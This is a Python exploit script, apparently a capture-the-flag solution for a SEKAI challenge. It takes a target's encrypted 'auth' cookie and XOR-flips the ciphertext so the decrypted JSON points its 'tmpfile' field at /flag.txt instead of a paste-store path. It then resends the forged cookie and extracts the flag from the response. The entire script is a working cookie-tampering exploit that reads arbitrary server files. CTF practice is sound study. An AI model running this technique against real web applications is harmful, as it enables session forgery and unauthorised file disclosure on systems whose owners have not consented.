#!/usr/bin/env python3
import base64
import re
import sys
from urllib.parse import unquote

import requests

url = sys.argv[1].rstrip("/")
session = requests.Session()
response = session.get(url + "/", timeout=10)
response.raise_for_status()

iv, tag, ciphertext = [base64.b64decode(x) for x in unquote(session.cookies["auth"]).split(".")]
current = f'{{"tmpfile":"/tmp/pastestore/{"a" * 32}"}}'.encode()
desired = f'{{"tmpfile":"/flag.txt","x":"{"a" * 32}"}}'.encode()
assert len(current) == len(desired) == len(ciphertext)
session.cookies.clear()
session.cookies.set("auth", ".".join(
    base64.b64encode(part).decode() for part in (
        iv, tag, bytes(a ^ b ^ c for a, b, c in zip(current, desired, ciphertext))
    )
))
response = session.get(url + "/", timeout=10)
response.raise_for_status()
match = re.search(r"SEKAI\{[0-9a-f]{32}\}", response.text)
assert match, "cookie tampering did not return a fresh flag"
print(match.group(0))
